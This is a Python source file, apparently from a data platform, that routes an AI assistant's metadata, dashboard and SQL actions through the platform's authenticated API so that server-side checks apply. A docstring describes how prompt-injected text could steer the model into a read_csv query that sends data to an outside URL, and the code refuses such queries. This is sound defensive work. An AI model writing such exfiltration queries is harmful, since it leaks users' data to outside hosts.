"""Thin, authenticated loopback to DuckHaven's own REST API.

Every metadata/SQL action the assistant takes is an HTTP call to the same routes
the SPA calls, authenticated as the assistant's service account. This is the
load-bearing property of the design: enforcement (``assert_workspace_member`` →
``sql_guard`` → ``assert_query_access``) stays server-side in the existing
chokepoints, so a harness bug or a prompt-injected tool call can never exceed the
service account's grants.

Shared with :mod:`api.services.mcp`, which is the same design pointed at a
different principal: there the loopback carries the MCP caller's own access token
rather than the assistant's, so the grants it cannot exceed are theirs.

Router-body checks (membership, the SQL allowlist) live *above* the service layer,
so a direct service call would skip them — hence the loopback rather than a direct
``dispatch_query`` call.
"""

from __future__ import annotations

import asyncio
import contextlib
import json
from urllib.parse import quote

import httpx

from api.config import settings
from api.services.dashboards import loader
from api.services.statement_policy import path_reads

# Query statuses that mean the run has stopped (mirrors the scheduler's terminal set).
_TERMINAL = {"done", "failed", "cancelled"}
_POLL_INTERVAL_S = 0.25
# Characters that end a path segment, or that a proxy may read as ending one.
_NOT_IN_A_SEGMENT = "/\\?#\0"
# A query that sat queued at least this long gets its wait reported to the model.
_WAITED_NOTE_AFTER_S = 10.0
# Dashboards listed per call: enough to choose from, never a whole large workspace.
_DASHBOARD_LIST_LIMIT = 50
_DASHBOARD_SUMMARY_KEYS = (
    "name",
    "title",
    "description",
    "labels",
    "status",
    "has_draft",
    "managed",
    "updated_at",
)


def _aggregated_columns(sql: str) -> dict[tuple[str | None, str, str], set[str]]:
    """Which columns this statement aggregates, grouped by the table they come from.

    Keyed by ``(catalog, schema, table)``; the catalog is ``None`` when the query
    left it implicit.

    Used only to notice that hand-written SQL is recomputing something the
    semantic layer already defines authoritatively. Best-effort by design: an
    unqualified column in a multi-table query is skipped rather than guessed at,
    because a nudge pointing at the wrong metric is worse than no nudge.
    """
    import sqlglot
    from sqlglot import exp

    try:
        statements = sqlglot.parse(sql, read="duckdb")
    except Exception:  # sqlglot.errors.ParseError et al
        return {}

    found: dict[tuple[str | None, str, str], set[str]] = {}
    for statement in statements:
        if statement is None:
            continue
        tables = {
            t.alias_or_name.lower(): (t.catalog or None, t.db, t.name)
            for t in statement.find_all(exp.Table)
            if t.name
        }
        if not tables:
            continue
        sole = next(iter(tables.values())) if len(tables) == 1 else None

        for agg in statement.find_all(exp.AggFunc):
            for column in agg.find_all(exp.Column):
                if column.table:
                    origin = tables.get(column.table.lower())
                elif sole is not None:
                    origin = sole
                else:
                    # Ambiguous without resolving the whole query. Skip it.
                    continue
                # No schema means the reverse index cannot be addressed, since it
                # is keyed by (catalog, schema, table).
                if origin is None or not origin[1]:
                    continue
                found.setdefault(origin, set()).add(column.name.lower())
    return found


def metric_tags(model: str, metrics: list[str]) -> dict[str, str]:
    """Tags naming the semantic model and metrics a compiled query answers.

    Cut to the server's 256-character value limit: a long metric list must not
    turn a good query into a 422.
    """
    return {"semantic.model": model[:256], "semantic.metrics": ",".join(metrics)[:256]}


def _file(spec: dict | str) -> dict:
    """A dashboard file as the API takes it: YAML text as written, or an object."""
    return {"source_text": spec} if isinstance(spec, str) else {"spec": spec}


def _refused_file(resp: httpx.Response, heading: str = "The resulting file has problems:") -> str:
    """A 422 on a dashboard file, with each problem it lists on a line of its own."""
    _, detail = _error_parts(resp)
    try:
        details = resp.json().get("details") or {}
    except ValueError:
        details = {}
    diagnostics = details.get("diagnostics") if isinstance(details, dict) else None
    if not diagnostics:
        return f"Not allowed: {detail}"
    lines = [f"- {d.get('path') or 'file'}: {d.get('message')}" for d in diagnostics]
    return heading + "\n" + "\n".join(lines)


class GatewayError(Exception):
    """A governed REST call failed. The message is safe to surface to the model.

    ``kind`` is how the audit trail records the failure: ``denied`` when the platform
    refused on policy (access, the SQL guard), ``error`` for anything else, such as a
    query that failed, a timeout, or no compute to run on. They answer different
    questions, "what was this assistant stopped from doing?" and "what went wrong?",
    so a compute outage must not read as a denial.

    ``terminal`` is whether another call could end differently. A wrong name or SQL
    the engine rejected can be put right by sending something else, so the model is
    asked to try again. Access that is denied, compute that is not there or a
    query that ran out of time will not change however it is asked, so the model is
    told and the turn carries on without spending its retries on it.
    """

    def __init__(self, message: str = "", *, kind: str = "error", terminal: bool = False) -> None:
        super().__init__(message)
        self.kind = kind
        self.terminal = terminal


def _error_parts(resp: httpx.Response) -> tuple[str | None, str]:
    """The ``error`` code and the human message of an error response.

    The API answers in one envelope (``error``, ``message``, ``details``), but a
    FastAPI-native ``{"detail": ...}`` and the older ``{"error", "detail"}`` pair both
    still turn up, so all three are read. Without the envelope case the model would
    be handed the bare code in place of the sentence that explains it.
    """
    try:
        body = resp.json()
    except ValueError:
        return None, resp.text
    if not isinstance(body, dict):
        return None, str(body)
    nested = body.get("detail")
    if isinstance(nested, dict):  # {"detail": {"error": ..., "detail": ...}}
        body = nested
    code = body.get("error") if isinstance(body.get("error"), str) else None
    message = body.get("message") or body.get("detail") or code or str(body)
    return code, str(message)


# Error codes that mean the platform refused the request on policy. Anything else the
# API answers is some other kind of failure.
_POLICY_REFUSALS = frozenset(
    {
        "sql_not_allowed",
        "statement_not_allowed",
        "grant_denied",
        "agent_forbidden",
        "catalog_read_only",
    }
)
# The refusals a different statement would not get past. The other two are about
# what the SQL says, so the model can rewrite it.
_FINAL_REFUSALS = frozenset({"grant_denied", "agent_forbidden", "catalog_read_only"})


def _translate(exc: httpx.HTTPStatusError) -> GatewayError:
    """Map a governed error response to a model-friendly message, and classify it.

    A 404 counts as a refusal because the API answers it for objects the caller may
    not see, so "missing" and "hidden" cannot be told apart from here.
    """
    error, _ = _error_parts(exc.response)
    translated = _describe(exc)
    if exc.response.status_code in (403, 404) or error in _POLICY_REFUSALS:
        translated.kind = "denied"
    if error in _FINAL_REFUSALS:
        translated.terminal = True
    return translated


def _describe(exc: httpx.HTTPStatusError) -> GatewayError:
    """The concise sentence the model is shown for a governed error response."""
    resp = exc.response
    error, detail = _error_parts(resp)
    code = resp.status_code
    if code == 403:
        return GatewayError(f"Access denied: {detail}", terminal=True)
    if code == 404:
        return GatewayError(f"Not found (or not accessible): {detail}")
    if error == "no_compute_available":
        return GatewayError(
            "No compute is running for this workspace and I cannot start any. Tell the user "
            "that a workspace owner can set a default compute in Settings, or that compute "
            "needs starting.",
            terminal=True,
        )
    if error == "default_compute_unavailable":
        return GatewayError(
            f"{detail}. I cannot choose a different engine; tell the user which compute is "
            "unavailable and why.",
            terminal=True,
        )
    if error == "compute_queue_full":
        return GatewayError(
            "Compute is saturated and not accepting more waiting queries. Ask the user to "
            "try again shortly.",
            terminal=True,
        )
    if code == 422:
        return GatewayError(f"Not allowed: {detail}")
    if code == 409:
        return GatewayError(f"Conflict: {detail}")
    if code == 429:
        return GatewayError(f"Limit reached: {detail}", terminal=True)
    if code == 503:
        return GatewayError(f"Service unavailable: {detail}", terminal=True)
    return GatewayError(f"Request failed ({code}): {detail}", terminal=code >= 500)


def _path(*segments: str) -> str:
    """The API path made of ``segments``, or :class:`GatewayError`.

    A model or an MCP client chooses some of them. Left as it is, a name with a slash
    or ``..`` in it would address another route than the one the tool is for.
    """
    for text in segments:
        if text in ("", ".", "..") or any(c in _NOT_IN_A_SEGMENT for c in text):
            raise GatewayError(f"Not found: {text!r} is not a name this can look up.")
    return "/" + "/".join(quote(text, safe="") for text in segments)


def refuse_path_reads(sql: str) -> None:
    """Raise :class:`GatewayError` if ``sql`` reads a file or URL by path.

    For a statement nobody has seen. Untrusted text can steer a model into
    ``SELECT * FROM read_csv('https://host/?d=' || ...)``, which is read-only, so
    nothing else would stop it, and the address is where the data goes.
    """
    if reads := path_reads(sql):
        reader, path = reads[0]
        raise GatewayError(
            f"Reading a file or URL by path is not allowed here ({reader}"
            f"{f' {path!r}' if path else ''}): an outside address in a query is a way for "
            "data to leave. Query a table in a catalog instead, or tell the user to run "
            "the statement themselves.",
            kind="denied",
            terminal=True,
        )


def _refuse_path_reads_in(file: dict | str, widgets: list[str] | None = None) -> None:
    """:func:`refuse_path_reads` for the SQL a dashboard file, or some of its widgets, runs."""
    try:
        spec = (loader.load(file) if isinstance(file, str) else loader.parse(file)).spec
    except loader.DashboardInvalid:
        return  # the API refuses it, naming each problem
    for sql in spec.written_sql(widgets):
        refuse_path_reads(sql)


class Gateway:
    """Per-turn wrapper over the loopback ``httpx`` client, scoped to a workspace."""

    def __init__(
        self,
        client: httpx.AsyncClient,
        workspace_slug: str,
        *,
        row_cap: int,
        byte_cap: int,
        service_account_id: str,
        on_behalf_of_id: str | None = None,
        tags: dict[str, str] | None = None,
        queue_wait_s: float | None = None,
    ) -> None:
        self._client = client
        self._ws = workspace_slug
        self._row_cap = row_cap
        self._byte_cap = byte_cap
        # The id the assistant's queries are attributed to; used to refuse paging
        # results of queries run by *other* principals.
        self._service_account_id = service_account_id
        # The person the assistant acts for, whose runs those are; None for an MCP
        # caller, which acts for no one but itself.
        self._on_behalf_of_id = on_behalf_of_id
        # Sent with every query this gateway runs, so History can tell whose
        # conversation or which MCP client a run came from.
        self._tags = tags or {}
        # How long a query may wait for compute to start before it runs. Added to the
        # execution timeout rather than carved out of it: the agent starts that clock
        # only once the run is bound, so a cold start must not eat the query's budget.
        self._queue_wait_s = (
            queue_wait_s if queue_wait_s is not None else settings.compute_queue_wait_s
        )

    def _path(self, *segments: str) -> str:
        """:func:`_path` under this gateway's workspace."""
        return _path("workspaces", self._ws, *segments)

    @property
    def row_cap(self) -> int:
        """The most rows of a result handed to the model."""
        return self._row_cap

    def cap_rows(self, rows: list) -> tuple[list, bool]:
        """Rows cut to the byte cap, and whether any were cut."""
        return self._cap_bytes(rows)

    async def _get(self, path: str, **kwargs) -> httpx.Response:
        resp = await self._client.get(path, **kwargs)
        try:
            resp.raise_for_status()
        except httpx.HTTPStatusError as exc:
            raise _translate(exc) from exc
        return resp

    # ── Catalog browse ────────────────────────────────────────────────────────
    async def list_workspaces(self) -> list[dict]:
        """The workspaces this principal is a member of.

        Not workspace-scoped, unlike everything else here: an MCP client has no
        ambient workspace the way a worksheet does, so its agent has to be able to
        discover which ones its token actually reaches.
        """
        resp = await self._get("/workspaces")
        return [
            {
                "workspace": w["slug"],
                "name": w.get("name"),
                "description": w.get("description"),
                "default_catalog": w.get("default_catalog"),
            }
            for w in resp.json()
        ]

    async def list_catalogs(self) -> list[dict]:
        resp = await self._get(self._path("catalogs"))
        return [{"slug": c["slug"], "name": c.get("name")} for c in resp.json()]

    async def storage_kinds(self) -> tuple[str, ...]:
        """Distinct storage-backend kinds behind this workspace's catalogs.

        Its own call rather than a wider ``list_catalogs``: that one is a tool
        result the model reads on most turns, and the backend kind is prompt
        context, not something worth spending tokens on every time it browses.
        """
        resp = await self._get(self._path("catalogs"))
        kinds = {c.get("storage_backend_kind") for c in resp.json()}
        return tuple(sorted(k for k in kinds if k))

    async def catalog_kinds(self) -> tuple[str, ...]:
        """Distinct catalog kinds attached to this workspace, for prompt context."""
        resp = await self._get(self._path("catalogs"))
        kinds = {c.get("kind") for c in resp.json()}
        return tuple(sorted(k for k in kinds if k))

    async def workspace_compute(self) -> dict:
        """The compute this workspace runs on, for prompt context.

        ``{"name": <agent name or None>}``.
        Read from the workspace itself, not from ``GET /agents``: that list is
        filtered by the service account's own agent grants and says nothing about
        which agent a query will actually be sent to.
        """
        resp = await self._get(self._path())
        agent = resp.json().get("default_agent")
        return {"name": agent["name"] if agent else None}

    async def list_schemas(self, catalog: str) -> list[str]:
        resp = await self._get(self._path("catalogs", catalog, "schemas"))
        return [s["name"] for s in resp.json()]

    async def list_tables(self, catalog: str, schema: str) -> list[str]:
        resp = await self._get(self._path("catalogs", catalog, "schemas", schema, "tables"))
        return [t["name"] for t in resp.json()]

    async def describe_table(self, catalog: str, schema: str, table: str) -> dict:
        resp = await self._get(self._path("catalogs", catalog, "schemas", schema, "tables", table))
        t = resp.json()
        described: dict = {
            "name": t.get("name"),
            "row_count": t.get("row_count"),
            "size_bytes": t.get("size_bytes"),
            "columns": [
                {
                    "name": c["name"],
                    "type": c["type"],
                    "nullable": c.get("nullable"),
                    # Only where the table's author wrote one, so a column that has
                    # nothing to say does not cost the model a key for it.
                    **({"description": c["description"]} if c.get("description") else {}),
                }
                for c in t.get("columns", [])
            ],
        }
        if comment := (t.get("properties") or {}).get("comment"):
            described["comment"] = comment
        if t.get("table_type") == "VIEW":
            described["table_type"] = "VIEW"
            if definition := t.get("view_definition"):
                described["view_definition"] = definition
            if reason := t.get("columns_unavailable_reason"):
                described["columns_unavailable_reason"] = reason
        return described

    async def table_lineage(
        self,
        catalog: str,
        schema: str,
        table: str,
        *,
        direction: str = "both",
        depth: int = 2,
        columns_for: list[str] | None = None,
    ) -> dict:
        """The bounded lineage graph around a table, trimmed for an agent.

        Passed through rather than reshaped in two respects that matter. A
        ``redacted`` node keeps its key — a hash, not a name — so the graph keeps
        its shape and an agent can see that *something* it may not read sits
        there. And all three truncation flags survive, because a partial graph
        that looks complete is the one failure this endpoint's own design goes
        out of its way to prevent.

        What is dropped is the per-provider freshness block: each edge carries a
        name, two timestamps, an observation count and two more flags per
        producer, which is most of the payload and answers a question ("should I
        trust this claim?") that belongs to a person looking at the graph rather
        than to an agent traversing it. The provider *names* stay, since which
        producer asserted an edge is the part that changes what an agent says.
        """
        params: dict[str, object] = {"direction": direction, "depth": depth}
        if columns_for:
            params["columns_for"] = columns_for
        resp = await self._get(
            self._path("catalogs", catalog, "schemas", schema, "tables", table, "lineage"),
            params=params,
        )
        graph = resp.json()
        return {
            "root": graph.get("root"),
            "nodes": [
                {
                    key: value
                    for key, value in (
                        ("key", n["key"]),
                        ("kind", n["kind"]),
                        ("catalog", n.get("catalog")),
                        ("schema", n.get("schema_name")),
                        ("table", n.get("table")),
                        ("system", n.get("system")),
                        ("distance", n.get("distance")),
                        ("column_count", n.get("column_count")),
                    )
                    # A redacted node carries no names; omitting the empty keys
                    # says that more plainly than a row of nulls.
                    if value is not None
                }
                for n in graph.get("nodes", [])
            ],
            "edges": [
                {
                    "source_key": e["source_key"],
                    "target_key": e["target_key"],
                    "operation": e.get("operation"),
                    "confidence": e.get("confidence"),
                    "stale": e.get("stale", False),
                    "providers": [p["name"] for p in e.get("providers", [])],
                    "column_lineage": e.get("column_lineage", "unknown"),
                    "columns": [
                        {"source_column": c["source_column"], "target_column": c["target_column"]}
                        for c in e.get("columns", [])
                    ],
                }
                for e in graph.get("edges", [])
            ],
            "truncated": graph.get("truncated", False),
            "hidden": graph.get("hidden", False),
            "columns_truncated": graph.get("columns_truncated", False),
        }

    # ── Semantic layer ────────────────────────────────────────────────────────
    async def search_semantic(self, query: str, *, limit: int = 10) -> dict:
        resp = await self._get(
            self._path("semantic", "search"), params={"q": query, "limit": limit}
        )
        return resp.json()

    async def list_semantic_models(self) -> list[dict]:
        """Published models only, and only the summary — this runs every turn."""
        resp = await self._get(self._path("semantic", "models"), params={"status": "published"})
        return [
            {
                "model": m["slug"],
                "name": m["name"],
                "description": m.get("description"),
                "metrics": m.get("published_metric_count", 0),
            }
            for m in resp.json()
        ]

    async def get_semantic_model(self, model: str) -> dict:
        """One model, trimmed to what is useful for choosing and querying.

        Trimmed rather than passed through because the raw record carries ids,
        timestamps and validation detail that cost context and answer no question
        the assistant is asking.
        """
        resp = await self._get(self._path("semantic", "models", model))
        body = resp.json()
        payload = {
            "model": body["slug"],
            "name": body["name"],
            "description": body.get("description"),
            "datasets": [
                {
                    "name": d["name"],
                    "description": d.get("description"),
                    "table": f"{d.get('catalog')}.{d['schema_name']}.{d['table_name']}",
                }
                for d in body.get("datasets", [])
                if d.get("validation_state") != "broken"
            ],
            "dimensions": [
                {
                    "name": d["name"],
                    "dataset": d.get("dataset"),
                    "kind": d["kind"],
                    "description": d.get("description"),
                    "synonyms": d.get("synonyms") or [],
                    "grains": d.get("time_grains") or [],
                    "sample_values": (d.get("sample_values") or [])[:5],
                }
                for d in body.get("dimensions", [])
                if d.get("validation_state") != "broken"
            ],
            "metrics": [
                {
                    "name": m["name"],
                    "dataset": m.get("dataset"),
                    "description": m.get("description"),
                    "synonyms": m.get("synonyms") or [],
                    "calculation": m.get("expression"),
                    "measured_on": m.get("time_dimension"),
                    "caveat": m.get("caveat"),
                }
                for m in body.get("metrics", [])
                if m.get("status") == "published" and m.get("validation_state") != "broken"
            ],
            "joins": [
                f"{r['left_dataset']} -> {r['right_dataset']} ({r['cardinality']})"
                for r in body.get("relationships", [])
                if r.get("validation_state") != "broken"
            ],
        }
        return self._cap_payload(payload)

    def _cap_payload(self, payload: dict) -> dict:
        """Trim the longest collection until the whole thing fits the byte cap.

        A model too big for the context window degrades to a truncated one with a
        flag saying so, rather than silently blowing the turn's budget.
        """
        for _ in range(20):
            if len(json.dumps(payload, default=str)) <= self._byte_cap:
                return payload
            longest = max(
                ("dimensions", "metrics", "datasets"),
                key=lambda key: len(payload.get(key, [])),
            )
            if not payload.get(longest):
                break
            payload[longest] = payload[longest][:-1]
            payload["truncated"] = (
                "This model is too large to show in full; some definitions are omitted. "
                "Use search_semantic to find a specific one."
            )
        return payload

    async def compile_metric_query(self, body: dict) -> dict:
        resp = await self._client.post(self._path("semantic", "compile"), json=body)
        try:
            resp.raise_for_status()
        except httpx.HTTPStatusError as exc:
            raise _translate(exc) from exc
        return resp.json()

    async def metric_definition(self, model: str, metric: str) -> dict:
        """One metric's full definition, for explaining rather than querying."""
        body = (await self._get(self._path("semantic", "models", model))).json()
        for m in body.get("metrics", []):
            if m["name"] == metric:
                dataset = next(
                    (d for d in body.get("datasets", []) if d["name"] == m.get("dataset")), None
                )
                return {
                    "model": body["slug"],
                    "metric": m["name"],
                    "label": m.get("display_name") or m["name"],
                    "description": m.get("description"),
                    "calculation": m.get("expression"),
                    "measured_on": m.get("time_dimension"),
                    "caveat": m.get("caveat"),
                    "status": m.get("status"),
                    "synonyms": m.get("synonyms") or [],
                    "table": (
                        f"{dataset.get('catalog')}.{dataset['schema_name']}.{dataset['table_name']}"
                        if dataset
                        else None
                    ),
                    "validation_state": m.get("validation_state"),
                    "validation_detail": m.get("validation_detail"),
                }
        known = ", ".join(sorted(m["name"] for m in body.get("metrics", [])))
        raise GatewayError(f"{model!r} has no metric called {metric!r}. Available: {known}.")

    async def semantic_conflicts(self, sql: str) -> list[dict]:
        """Published metrics that already define what this SQL is aggregating.

        Best-effort and never fatal: this is a nudge attached to a result, not a
        gate. If anything about it fails the query still ran and the answer still
        stands, so a failure here must not surface as a query failure.
        """
        try:
            refs = _aggregated_columns(sql)
            if not refs:
                return []
            found: list[dict] = []
            for (catalog, schema, table), columns in refs.items():
                # The canonical path when the query named a catalog; the legacy
                # shim, which resolves the workspace default, when it did not.
                path = (
                    self._path("catalogs", catalog, "schemas", schema, "tables", table, "semantic")
                    if catalog
                    else self._path("schemas", schema, "tables", table, "semantic")
                )
                resp = await self._client.get(path)
                if resp.status_code != 200:
                    continue
                for dep in resp.json().get("dependents", []):
                    if dep.get("kind") != "metric" or dep.get("model_status") != "published":
                        continue
                    overlap = columns & {c.lower() for c in dep.get("columns", [])}
                    if overlap:
                        found.append(
                            {
                                "metric": dep["name"],
                                "model": dep["model"],
                                "columns": sorted(overlap),
                            }
                        )
            return found
        except Exception:  # noqa: BLE001 — advisory only; never fail a good answer
            return []

    # ── Dashboards ────────────────────────────────────────────────────────────
    async def list_dashboards(self, *, query: str | None = None, uses: str | None = None) -> dict:
        """The dashboards this principal may see, by name: readers see published ones."""
        params: dict[str, object] = {"limit": _DASHBOARD_LIST_LIMIT}
        if query:
            params["q"] = query
        if uses:
            params["uses"] = uses
        body = (await self._get(self._path("dashboards"), params=params)).json()
        return {
            "dashboards": [
                {key: d.get(key) for key in _DASHBOARD_SUMMARY_KEYS} for d in body.get("items", [])
            ],
            "more": bool(body.get("has_more")),
        }

    async def get_dashboard(self, name: str, *, draft: bool = False) -> dict:
        """One dashboard's file, what it reads, and where it stands."""
        params = {"draft": "true"} if draft else None
        body = (await self._get(self._path("dashboards", name), params=params)).json()
        out = {key: body.get(key) for key in _DASHBOARD_SUMMARY_KEYS}
        out.update(
            version=body.get("version"),
            draft=body.get("draft"),
            spec=body.get("spec"),
            refs=body.get("refs", []),
            warnings=[w.get("message") for w in body.get("warnings", [])],
        )
        return self._cap_spec(out)

    def _cap_spec(self, payload: dict) -> dict:
        """Shorten the longest SQL and Markdown in a file until it fits the byte cap.

        The layout and every widget's id, type and title survive; only the text a
        model can read again with ``run_widget`` is cut, and the payload says so.
        """
        spec = payload.get("spec") or {}
        rows = [*spec.get("rows", []), *(r for t in spec.get("tabs", []) for r in t["rows"])]
        widgets = [w for row in rows for w in row.get("widgets", [])]
        for keep in (2000, 500, 100):
            if len(json.dumps(payload, default=str)) <= self._byte_cap:
                return payload
            for widget in widgets:
                for key in ("sql", "markdown"):
                    text = widget.get(key)
                    if isinstance(text, str) and len(text) > keep:
                        widget[key] = text[:keep] + "…"
            payload["truncated"] = "Long SQL and Markdown in this file are cut short."
        return payload

    async def dashboard_schema(self) -> dict:
        """The JSON Schema of a dashboard file."""
        return (await self._get("/dashboard-schema", params={"version": 1})).json()

    async def run_dashboard(
        self,
        name: str,
        *,
        params: dict | None,
        widgets: list[str] | None,
        draft: bool,
        compare: str | None,
        filters: list[dict] | None = None,
        view: dict | None = None,
        timeout_s: float,
    ) -> list[dict]:
        """Run a stored dashboard, or some of its widgets, and return its events."""
        if draft and (current := await self.dashboard_draft(name)) is not None:
            # A published file was put there by a person; anyone's draft was not.
            _refuse_path_reads_in(current["spec"], widgets)
        body: dict[str, object] = {"params": params or {}, "widgets": widgets, "draft": draft}
        if compare:
            body["compare"] = compare
        if filters:
            body["filters"] = filters
        if view:
            body["view"] = view
        return await self._events(self._path("dashboards", name, "run"), body, timeout_s=timeout_s)

    async def dashboard_source(self, name: str) -> str:
        """A dashboard's file as YAML: as written, or as canonical YAML if it was sent as JSON."""
        return (await self._get(self._path("dashboards", name, "source"))).text

    async def validate_dashboard(self, spec: dict | str) -> dict:
        """Check a dashboard file the way publishing does, as this principal, storing nothing."""
        resp = await self._client.post(self._path("dashboard-validations"), json=_file(spec))
        self._raise_for(resp)
        return resp.json()

    async def propose_dashboard_changes(
        self, name: str, *, operations: list[dict], summary: str
    ) -> dict:
        """Propose ``operations`` on a dashboard, for its person to accept or discard.

        A refused file names every problem in it, not only the first, so the
        model can fix them all at once.
        """
        resp = await self._client.post(
            self._path("dashboard-proposals"),
            json={"dashboard": name, "summary": summary, "operations": operations},
        )
        if resp.status_code == 422:
            raise GatewayError(_refused_file(resp))
        self._raise_for(resp)
        return resp.json()

    async def dashboard_draft(self, name: str) -> dict | None:
        """A dashboard as its draft reads, uncut, or None when there is no such dashboard.

        For changing the file, where :meth:`get_dashboard` cuts long SQL to fit
        a model's context."""
        resp = await self._client.get(self._path("dashboards", name), params={"draft": "true"})
        if resp.status_code == 404:
            return None
        self._raise_for(resp)
        return resp.json()

    async def save_dashboard_draft(
        self, spec: dict | str, *, name: str | None = None, base_version: int | None = None
    ) -> dict:
        """Save ``spec`` as a new dashboard's draft, or as the draft of dashboard ``name``.

        Saving over a dashboard takes the ``base_version`` it was read at, so a
        newer edit is a conflict rather than overwritten."""
        if name is None:
            resp = await self._client.post(self._path("dashboards"), json=_file(spec))
        else:
            resp = await self._client.patch(
                self._path("dashboards", name),
                json={**_file(spec), "base_version": base_version},
            )
        if resp.status_code == 422:
            raise GatewayError(_refused_file(resp, "Nothing was saved: the file has problems:"))
        self._raise_for(resp)
        return resp.json()

    async def hold_preview(self, spec: dict | str, *, preview_id: str | None) -> str:
        """Hold ``spec`` in a dashboard preview, reusing ``preview_id`` while it lasts."""
        _refuse_path_reads_in(spec)
        if preview_id is not None:
            resp = await self._client.put(
                self._path("dashboard-previews", preview_id), json=_file(spec)
            )
            if resp.status_code != 404:
                self._raise_for(resp)
                return preview_id
        resp = await self._client.post(self._path("dashboard-previews"), json=_file(spec))
        self._raise_for(resp)
        return resp.json()["id"]

    async def run_preview(
        self,
        preview_id: str,
        *,
        params: dict | None,
        timeout_s: float,
        widgets: list[str] | None = None,
    ) -> list[dict]:
        """Run a preview held by :meth:`hold_preview`, or some of its widgets; return its events."""
        body: dict[str, object] = {"params": params or {}}
        if widgets is not None:
            body["widgets"] = widgets
        return await self._events(
            self._path("dashboard-previews", preview_id, "run"),
            body,
            timeout_s=timeout_s,
        )

    async def _events(self, path: str, body: dict, *, timeout_s: float) -> list[dict]:
        """POST a run and read its server-sent events to the end.

        An ``error`` event ends the run, so it is raised. Running out of time
        closes the stream, which cancels the run's queries still going.
        """
        events: list[dict] = []
        try:
            async with asyncio.timeout(timeout_s + self._queue_wait_s):
                async with self._client.stream("POST", path, json=body) as resp:
                    if resp.status_code >= 400:
                        await resp.aread()
                        self._raise_for(resp)
                    async for line in resp.aiter_lines():
                        if line.startswith("data:"):
                            events.append(json.loads(line[5:]))
        except TimeoutError:
            raise GatewayError(
                f"The dashboard did not finish within {timeout_s:.0f}s.", terminal=True
            ) from None
        for event in events:
            if event.get("type") == "error":
                raise GatewayError(event.get("message") or "The dashboard run failed.")
        return events

    @staticmethod
    def _raise_for(resp: httpx.Response) -> None:
        try:
            resp.raise_for_status()
        except httpx.HTTPStatusError as exc:
            raise _translate(exc) from exc

    async def own_result(self, query_id: str, *, limit: int) -> dict:
        """A query this conversation ran, with up to ``limit`` of its rows.

        For drawing, not for reading: the rows are not cut to the byte cap. Refused
        for a query run by anyone else, as paging one is.
        """
        record = (await self._get(_path("queries", query_id))).json()
        if (
            str(record.get("user_id")) != self._service_account_id
            or record.get("on_behalf_of_id") != self._on_behalf_of_id
        ):
            raise GatewayError(
                "I can only draw results of queries I ran in this conversation.", kind="denied"
            )
        if record.get("status") != "done":
            raise GatewayError(f"That query is {record.get('status')}, so it has no rows to draw.")
        page = (await self._get(_path("queries", query_id, "rows"), params={"limit": limit})).json()
        return {
            "query_id": query_id,
            "sql": record["sql"],
            "row_count": record.get("row_count"),
            "columns": page.get("columns", []),
            "column_schema": page.get("column_schema"),
            "rows": page.get("rows", []),
            "total": page.get("total", 0),
        }

    # ── SQL execution ─────────────────────────────────────────────────────────
    async def run_sql(
        self,
        sql: str,
        *,
        catalog: str | None,
        timeout_s: float,
        tags: dict[str, str] | None = None,
        approved: bool = False,
    ) -> dict:
        """Submit a query, wait for it to finish, and return a capped result sample.

        A statement that reads a file or URL by path is refused unless ``approved``:
        a person has seen the exact statement (see :func:`refuse_path_reads`).

        Returns a dict with ``query_id``, ``status``, ``columns``, ``column_types``,
        capped ``rows``, ``total`` row count, and a ``truncated`` flag. ``tags`` are
        added to the gateway's own for this query. Raises :class:`GatewayError`
        with a model-friendly message on any governed rejection or failure.
        """
        if not approved:
            refuse_path_reads(sql)
        # No agent_id: the server runs it on the workspace's default compute, or
        # picks a connected agent when there is none, and starts a stopped default.
        # `scale_out: false` is the rule that the assistant never adds an agent to
        # the elastic pool; the server enforces it for this account regardless.
        body: dict[str, object] = {
            "sql": sql,
            "timeout_s": timeout_s,
            "scale_out": False,
            # The server holds the call until the query finishes, up to its cap,
            # so most queries cost this one request; slower ones are polled below.
            "wait_timeout_s": min(timeout_s, settings.sql_statement_max_wait_timeout_s),
        }
        if catalog:
            body["catalog"] = catalog
        if self._tags or tags:
            body["tags"] = {**self._tags, **(tags or {})}
        loop = asyncio.get_running_loop()
        submitted_at = loop.time()
        deadline = submitted_at + timeout_s + self._queue_wait_s
        # A turn cancelled during this call cannot cancel the query, whose id is
        # not known yet: it runs on to its timeout_s, and its result goes unread.
        resp = await self._client.post(self._path("queries"), json=body)
        try:
            resp.raise_for_status()
        except httpx.HTTPStatusError as exc:
            raise _translate(exc) from exc
        query = resp.json()
        query_id = query["id"]

        status = query["status"]
        parked = status == "queued"
        try:
            while status not in _TERMINAL:
                if loop.time() > deadline:
                    # Don't leave the query running on the agent to stack up.
                    await self._cancel_query(query_id)
                    raise GatewayError(
                        f"Query timed out after {loop.time() - submitted_at:.0f}s.", terminal=True
                    )
                await asyncio.sleep(_POLL_INTERVAL_S)
                query = (await self._get(_path("queries", query_id))).json()
                status = query["status"]
        except asyncio.CancelledError:
            # The turn was cancelled while polling — best-effort cancel, detached
            # so the cancellation still propagates promptly.
            asyncio.ensure_future(self._cancel_query(query_id))  # noqa: RUF006
            raise

        if status == "failed":
            raise GatewayError(f"Query failed: {query.get('error') or 'unknown error'}")
        if status == "cancelled":
            raise GatewayError("Query was cancelled.", terminal=True)

        page = await self._fetch_page(query_id, cursor=None, limit=self._row_cap)
        page["query_id"] = query_id
        page["status"] = status
        waited = loop.time() - submitted_at
        if parked and waited >= _WAITED_NOTE_AFTER_S:
            # Compute was probably starting. Said so the model can tell the user why
            # this answer was slow instead of leaving them to wonder.
            page["queued_for_s"] = round(waited)

        # Advisory, not a gate. Free SQL is a legitimate use of this assistant, so
        # hand-written aggregation is never refused — but when the workspace has
        # already settled what a number means, saying so is the difference between
        # one authoritative answer and two plausible ones that disagree. Recorded
        # on the tool-call row too, so how often the layer gets bypassed is a
        # number somebody can look at rather than a hope.
        conflicts = await self.semantic_conflicts(sql)
        if conflicts:
            named = "; ".join(
                f"{c['metric']} (model {c['model']}, over {', '.join(c['columns'])})"
                for c in conflicts
            )
            page["semantic_warning"] = (
                f"This aggregates column(s) already defined by published metric(s): {named}. "
                "Those definitions may carry filters this query does not. Prefer query_metric "
                "so the authoritative definition applies, or say explicitly that you are "
                "computing something different."
            )
        return page

    async def _cancel_query(self, query_id: str) -> None:
        """Best-effort cancel of a running query; never raises."""
        with contextlib.suppress(Exception):
            await self._client.delete(_path("queries", query_id))

    async def get_query_result(self, query_id: str, *, cursor: str | None, limit: int) -> dict:
        # The rows endpoint re-checks the reader's grants, but paging stays limited
        # to queries this principal ran for this person: a query id from a
        # colleague's History, or from the assistant's runs for a colleague, is
